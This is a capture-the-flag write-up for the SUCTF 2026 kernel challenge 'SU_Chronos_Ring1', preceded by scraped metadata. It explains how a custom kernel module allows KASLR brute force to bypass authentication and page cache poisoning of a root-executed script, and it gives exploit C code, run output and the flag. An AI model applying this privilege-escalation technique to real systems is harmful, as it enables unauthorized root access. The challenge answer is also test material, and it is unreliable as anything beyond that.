---
title: "SU_Chronos_Ring1"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_rop"
tags:
  - "Pwn"
  - "Difficulty"
  - "Hard"
  - "Flag"
  - "SUCTF"
  - "JEQG2YLEMUQGCIDNNFZXIYLLMUWCASJANBXXAZJAPFXXKIDXN5XCO5BANVQWWZJANF2A"
attack_chain: "c → [+] Auth OK at slot 95, kfree=0xffffffff8d1762b0 → **AUTH bypass via KASLR brute force**: The auth check computes `((kfree >> 4) & 0xfffffffffffe0000) ^ key ^ value` and compares to a constant. Since `kfree`'s base offset is known from the vmlinux, we"
key_payload: "CTF{JEQG2YLEMUQGCIDNNFZXIYLLMUWCASJANBXXAZJAPFXXKIDXN5XCO5BANVQWWZJANF2A====}"
one_liner: "SU_Chronos_Ring1"
lesson: "- **Page cache poisoning** is a powerful kernel attack primitive — if you can write to a file's page cache pages, the kernel will serve your modified content to all readers, including privileged processes.
- **KASLR brute force** is feasible when failed attempts don't crash (only ~512 guesses needed for standard x86_64 KASLR).
- The FNV-1a hash check on the filename \"job\" was a targeted restriction — only `/tmp/job` could be opened, which conveniently is the root cron target.
- `set_page_dirty` "
quality: "medium"
full_path: "suctf-2026-writeups-SU_Chronos_Ring1.full.md"
meta_path: "suctf-2026-writeups-SU_Chronos_Ring1.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SU_Chronos_Ring1"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 2
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/pwn/su_chronosring1.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SU_Chronos_Ring1

# SU_Chronos_Ring1

**Category:** Pwn | **Difficulty:** Hard | **Flag:** `SUCTF{JEQG2YLEMUQGCIDNNFZXIYLLMUWCASJANBXXAZJAPFXXKIDXN5XCO5BANVQWWZJANF2A====}`

## TL;DR
A kernel module (`chronos_ring.ko`) exposes a device that allows creating kernel buffers, pinning user pages, and creating "views" backed by page cache pages. By brute-forcing KASLR to pass authentication, we can poison the page cache of `/tmp/job` (a script executed by root every 3 seconds) to escalate privileges and read the flag.

## What We're Given
- `bzImage` — Linux 6.12.0 kernel
- `chronos_ring.ko` — Custom kernel module (not stripped)
- `initramfs.cpio.gz` — Root filesystem with busybox
- QEMU launch script with KASLR, PTI, SMP 2
- Remote: `nc 101.245.64.169 10001`

The init script:
- Loads the kernel module, creates `/dev/chronos_ring` (world-accessible)
- Creates `/tmp/job` containing a harmless shell script
- Runs `/tmp/job` as root in a loop every 3 seconds
- Drops to `ctf` (uid 1000) user shell
- Flag at `/flag` is root-only (chmod 400)

## Initial Recon

The kernel module is not stripped, so symbols are visible. Key functions:
- `chronos_ioctl` — Main ioctl handler (10 commands, 0x1001-0x100a)
- `chronos_mmap` — Maps buffer data to userspace
- Various RCU callbacks and GC workers for cleanup

Using `objdump -d -r` with relocations, I reconstructed the full module logic.

## The Vulnerability / Trick

This is a **page cache poisoning** attack through a kernel module.

### Module Architecture

The module maintains a global context with a buffer struct containing:
- Kernel-allocated page data (via `get_free_pages`)
- File references (via `fget`)
- Page cache folios (via `read_cache_page`)
- User-pinned pages
- "Views" — RCU-protected snapshots backed by either allocated pages or page cache pages

### Key Ioctl Commands

| Cmd | Purpose |
|-----|---------|
| 0x1001 | CREATE_BUF — Allocate a kernel buffer |
| 0x1002 | AUTH — Authenticate (checks a hash involving kfree's address) |
| 0x1003 | PIN_PAGE — Pin a user page into the kernel |
| 0x1004 | OPEN_FILE — Open a file by fd, load its page into cache (FNV-1a check on filename = "job") |
| 0x1005 | CREATE_VIEW — Create a view backed by the page cache page |
| 0x1007 | WRITE_BUF — Copy data from userspace into the kernel buffer |
| 0x1008 | SYNC_VIEW — memcpy from buffer to view (page cache page!) + `set_page_dirty` |

### The Attack Chain

1. **AUTH bypass via KASLR brute force**: The auth check computes `((kfree >> 4) & 0xfffffffffffe0000) ^ key ^ value` and compares to a constant. Since `kfree`'s base offset is known from the vmlinux, we only need to guess the KASLR slide (512 possible values, 2MB-aligned). Each failed auth just returns -1, no crash.

2. **Page cache poisoning**: After auth, we can:
   - Write arbitrary data to the kernel buffer (via mmap or WRITE_BUF)
   - Open `/tmp/job` and load its page cache page (OPEN_FILE checks FNV-1a("job") = 0xddd42fdc)
   - Create a view backed by that page cache page
   - SYNC copies our buffer data into the page cache page and marks it dirty

3. **Privilege escalation**: The root cron loop executes `/tmp/job` every 3 seconds. Since we poisoned its page cache, the kernel serves our malicious content when root reads the file. Our script does `chmod 644 /flag && cp /flag /tmp/f`.

## Building the Exploit

```c
// 1. Create buffer
ioctl(dev, 0x1001, 0);

// 2. Brute-force KASLR auth (512 attempts)
for (int i = 0; i < 1024; i++) {
    uint64_t kfree = KERNEL_BASE + i * 0x200000 + KFREE_OFFSET;
    uint64_t derived = (kfree >> 4) & 0xfffffffffffe0000ULL;
    struct { uint64_t key; uint32_t val, pad; } a = {
        .key = derived ^ 0xf372fe94f82b3c6eULL
    };
    if (ioctl(dev, 0x1002, &a) == 0) break; // Found KASLR slide
}

// 3. Write malicious script via mmap
char *mapped = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED, dev, 0);
memcpy(mapped, "#!/bin/sh\nchmod 644 /flag\ncp /flag /tmp/f\n", ...);

// 4. Pin user page (sets required flag)
char *pin = mmap(NULL, 4096, ...);
ioctl(dev, 0x1003, &(struct{uint64_t addr;}){{(uint64_t)pin}});

// 5. Open /tmp/job, load page cache
int job_fd = open("/tmp/job", O_RDONLY);
ioctl(dev, 0x1004, &(struct{uint32_t fd, idx;}){{job_fd, 0}});

// 6. Create view backed by page cache page
ioctl(dev, 0x1005, 0);

// 7. Sync: copy buffer → page cache (+ set_page_dirty)
ioctl(dev, 0x1008, &(struct{uint32_t a,b,size,off;}){{0, 0, 4096, 0}});

// 8. Wait for root cron to execute poisoned /tmp/job
sleep(5);
// Flag is now readable at /flag or /tmp/f
```

## Running It

The exploit was compiled as a static x86_64 binary, base64+gzip uploaded to the remote QEMU VM, and executed:

```
[+] Auth OK at slot 95, kfree=0xffffffff8d1762b0
[+] Page cache poisoned! Waiting for root cron...
[+] FLAG: SUCTF{JEQG2YLEMUQGCIDNNFZXIYLLMUWCASJANBXXAZJAPFXXKIDXN5XCO5BANVQWWZJANF2A====}
```

## Key Takeaways
- **Page cache poisoning** is a powerful kernel attack primitive — if you can write to a file's page cache pages, the kernel will serve your modified content to all readers, including privileged processes.
- **KASLR brute force** is feasible when failed attempts don't crash (only ~512 guesses needed for standard x86_64 KASLR).
- The FNV-1a hash check on the filename "job" was a targeted restriction — only `/tmp/job` could be opened, which conveniently is the root cron target.
- `set_page_dirty` after the write ensures the kernel treats the page as modified, making the poisoning persistent in the page cache.
